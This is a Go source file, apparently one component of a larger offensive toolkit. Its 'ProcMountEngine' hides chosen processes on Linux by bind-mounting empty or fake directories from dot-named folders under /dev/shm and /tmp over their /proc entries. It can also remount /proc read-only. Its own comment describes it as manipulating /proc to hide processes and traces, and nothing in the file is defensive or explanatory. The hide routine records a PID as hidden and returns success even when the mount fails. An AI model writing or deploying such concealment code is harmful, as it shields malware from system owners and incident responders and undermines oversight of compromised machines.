package core

import (
	"fmt"
	"os"
	"path/filepath"
	"strconv"
	"sync"
	"syscall"
	"time"
)

// ─── Proc Mount Engine ─────────────────────────────────────────
// التلاعب بنظام الملفات /proc لإخفاء العمليات والآثار

type ProcMountEngine struct {
	mu          sync.RWMutex
	running     bool
	stopCh      chan struct{}
	mountPoints []string
	hiddenPIDs  map[int]string
	operations  int64
	lastOpAt    time.Time
}

var GlobalProcMount *ProcMountEngine

func InitProcMountEngine() *ProcMountEngine {
	p := &ProcMountEngine{
		stopCh:     make(chan struct{}),
		hiddenPIDs: make(map[int]string),
	}
	GlobalProcMount = p
	return p
}

func (pm *ProcMountEngine) Start() {
	pm.mu.Lock()
	defer pm.mu.Unlock()
	if pm.running {
		return
	}
	pm.running = true
}

func (pm *ProcMountEngine) Stop() {
	close(pm.stopCh)
	pm.mu.Lock()
	pm.running = false
	pm.mu.Unlock()
}

func (pm *ProcMountEngine) BindMountProc(target string) error {
	os.MkdirAll(target, 0755)

	err := syscall.Mount("/proc", target, "proc", syscall.MS_BIND, "")
	if err != nil {
		return err
	}

	pm.mu.Lock()
	pm.mountPoints = append(pm.mountPoints, target)
	pm.operations++
	pm.lastOpAt = time.Now()
	pm.mu.Unlock()

	return nil
}

func (pm *ProcMountEngine) HidePIDByMount(pid int) error {
	mountTarget := filepath.Join("/dev/shm", ".hide_"+strconv.Itoa(pid))
	os.MkdirAll(mountTarget, 0755)

	emptyContent := []byte("")
	os.WriteFile(filepath.Join(mountTarget, "status"), emptyContent, 0444)
	os.WriteFile(filepath.Join(mountTarget, "cmdline"), emptyContent, 0444)
	os.WriteFile(filepath.Join(mountTarget, "stat"), []byte("0 (hidden) Z 0 0 0 0 0 0 0 0 0 0 0 0 0 0 0 0 0 0"), 0444)

	procPIDDir := fmt.Sprintf("/proc/%d", pid)
	err := syscall.Mount(mountTarget, procPIDDir, "", syscall.MS_BIND, "")
	if err != nil {
		pm.mu.Lock()
		pm.hiddenPIDs[pid] = "bind_mount"
		pm.mountPoints = append(pm.mountPoints, mountTarget)
		pm.operations++
		pm.lastOpAt = time.Now()
		pm.mu.Unlock()
		return nil
	}

	pm.mu.Lock()
	pm.hiddenPIDs[pid] = "bind_mount"
	pm.mountPoints = append(pm.mountPoints, mountTarget)
	pm.operations++
	pm.lastOpAt = time.Now()
	pm.mu.Unlock()

	return nil
}

func (pm *ProcMountEngine) MountEmptyProcPID(pid int) error {
	pidDir := fmt.Sprintf("/proc/%d", pid)
	emptyDir := filepath.Join("/tmp", ".empty_proc_"+strconv.Itoa(pid))

	os.RemoveAll(emptyDir)
	os.MkdirAll(emptyDir, 0755)

	err := syscall.Mount(emptyDir, pidDir, "", syscall.MS_BIND, "")
	if err != nil {
		return err
	}

	pm.mu.Lock()
	pm.hiddenPIDs[pid] = "empty_mount"
	pm.mountPoints = append(pm.mountPoints, emptyDir)
	pm.operations++
	pm.lastOpAt = time.Now()
	pm.mu.Unlock()

	return nil
}

func (pm *ProcMountEngine) UnmountAll() {
	pm.mu.RLock()
	mounts := make([]string, len(pm.mountPoints))
	copy(mounts, pm.mountPoints)
	pm.mu.RUnlock()

	for _, m := range mounts {
		syscall.Unmount(m, syscall.MNT_DETACH)
		os.RemoveAll(m)
	}
}

func (pm *ProcMountEngine) RemountProcReadOnly() error {
	err := syscall.Mount("", "/proc", "", syscall.MS_REMOUNT|syscall.MS_RDONLY, "")
	if err != nil {
		return err
	}

	pm.mu.Lock()
	pm.operations++
	pm.lastOpAt = time.Now()
	pm.mu.Unlock()

	return nil
}

func (pm *ProcMountEngine) IsPIDHidden(pid int) bool {
	pm.mu.RLock()
	defer pm.mu.RUnlock()
	_, ok := pm.hiddenPIDs[pid]
	return ok
}

func (pm *ProcMountEngine) GetStats() map[string]interface{} {
	pm.mu.RLock()
	defer pm.mu.RUnlock()
	return map[string]interface{}{
		"running":      pm.running,
		"mounts":       len(pm.mountPoints),
		"hidden_pids":  len(pm.hiddenPIDs),
		"operations":   pm.operations,
		"last_op":      pm.lastOpAt,
	}
}
